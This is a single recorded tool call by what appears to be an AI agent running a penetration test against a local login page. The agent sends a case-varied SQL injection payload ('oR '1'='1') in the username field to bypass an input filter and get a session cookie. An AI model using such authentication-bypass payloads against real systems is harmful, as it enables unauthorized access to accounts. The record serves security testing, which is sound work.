# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if returns success+cookie then SQLi works; if Invalid input again then filter blocks all common patterns","directly_call_identifier":"login_sqli_case_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=emp%27%20oR%20%271%27%3D%271\u0026password=emppassword\u0026role=employee","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

